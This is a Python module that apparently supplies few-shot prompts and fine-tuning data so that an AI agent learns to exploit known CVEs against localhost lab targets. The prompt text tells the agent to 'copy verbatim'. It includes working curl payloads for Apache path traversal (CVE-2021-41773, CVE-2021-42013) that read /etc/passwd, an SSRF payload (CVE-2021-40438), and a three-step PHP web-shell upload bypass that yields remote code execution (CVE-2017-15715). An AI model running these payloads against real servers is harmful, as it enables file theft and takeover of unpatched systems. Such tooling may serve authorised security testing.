"""Base de few-shot examples indexée par CVE ID."""

import json as _json
from pathlib import Path as _Path

FEW_SHOT = {
    "CVE-2021-41773": """
EXAMPLE (copy verbatim, replace host only):
curl -s --path-as-is "http://localhost:8080/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"
Result: root:x:0:0 [SUCCESS]
Encoding: .%2e for first segment, %2e%2e for others. 4 segments total.
""",
    "CVE-2021-42013": """
EXAMPLE (copy verbatim, replace host only):
curl -s --path-as-is 'http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd'
Result: root:x:0:0 [SUCCESS]
Encoding: .%%32%65 = dot + double-encoded dot. EXACTLY 7 segments.
""",
    "CVE-2021-40438": """
THIS IS A SSRF VULNERABILITY. Do NOT try to read /etc/passwd locally.
The goal is to make the Apache server forward a request to http://example.com/

EXAMPLE (copy verbatim):
curl -s "http://localhost:8080/?unix:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA|http://example.com/"
SUCCESS: Response contains "Example Domain" or "<title>Example Domain</title>"
""",
    "CVE-2017-15715": """
FILE UPLOAD BYPASS + RCE — execute these 3 commands in exact order:

Step 1: echo '<?php system($_GET["cmd"]); ?>' > /tmp/shell.php
Step 2: curl -s -X POST -F "file=@/tmp/shell.php" -F $'name=evil.php\\x0a' http://localhost:8081/
Step 3: curl -s "http://localhost:8081/evil.php%0a?cmd=id"
SUCCESS: Response contains uid= (e.g. uid=33(www-data)) [RCE confirmed]
""",
}


def _load_from_finetune_pairs(
    finetune_dir=str(_Path(__file__).resolve().parent / "data" / "finetune")
) -> dict:
    """
    Charge les few-shot depuis les pairs JSON de fine-tuning.
    Format attendu (confirmé) :
      - output           : commande curl avec TARGET comme placeholder
      - primitives       : vuln_type, vulnerable_endpoint, encoding_technique,
                           success_condition, http_method
      - exploit_type     : file_read | auth_bypass | rce | ssrf | path_traversal
    """

    # Dériver le marqueur depuis success_condition (texte libre)
    _COND_MAP = [
        ("passwd",            "root:x:0:0"),
        ("file read",         "root:x:0:0"),
        ("file_read",         "root:x:0:0"),
        ("disclosed",         "root:x:0:0"),
        ("uid=",              "uid="),
        ("code execution",    "uid="),
        ("remote code",       "uid="),
        ("authentication",    "BYPASS_OK_200"),
        ("bypass",            "BYPASS_OK_200"),
        ("sql",               "root"),
        ("injection",         "root"),
    ]

    # Fallback par exploit_type si success_condition ne matche rien
    _TYPE_MAP = {
        "file_read":      "root:x:0:0",
        "path_traversal": "root:x:0:0",
        "rce":            "uid=",
        "auth_bypass":    "BYPASS_OK_200",
        "ssrf":           "root:x:0:0",
        "sqli":           "root",
        "other":          "root:x:0:0",
    }

    loaded = {}

    for pair_file in sorted(_Path(finetune_dir).glob("pair_CVE-*.json")):
        try:
            data = _json.load(open(pair_file))

            cve_id = data.get("cve_id", "")
            if not cve_id or cve_id in FEW_SHOT:
                continue

            cmd = data.get("output", "").strip()
            if not cmd or not cmd.startswith("curl"):
                continue

            primitives   = data.get("primitives", {})
            exploit_type = data.get("exploit_type", "other")

            # Dériver le marqueur de succès
            success_cond = primitives.get("success_condition", "").lower()
            marker = ""
            for keyword, m in _COND_MAP:
                if keyword in success_cond:
                    marker = m
                    break
            if not marker:
                marker = _TYPE_MAP.get(exploit_type, "root:x:0:0")

            # Construire le bloc few-shot
            encoding  = primitives.get("encoding_technique", "")
            endpoint  = primitives.get("vulnerable_endpoint", "")
            vuln_param = primitives.get("vulnerable_parameter", "")
            method    = primitives.get("http_method", "GET")

            block = (
                f"\nEXAMPLE (replace TARGET:PORT with actual host:port):\n"
                f"{cmd}\n"
                f"Result: {marker} [SUCCESS]\n"
                f"Method: {method}\n"
            )
            if encoding:
                block += f"Encoding: {encoding}\n"
            if endpoint and vuln_param:
                block += f"Endpoint: {endpoint} | Payload: {vuln_param}\n"

            loaded[cve_id] = block

        except Exception:
            continue

    return loaded


FEW_SHOT.update(_load_from_finetune_pairs())


def get_fewshot(cve_id: str) -> str:
    return FEW_SHOT.get(cve_id, "")
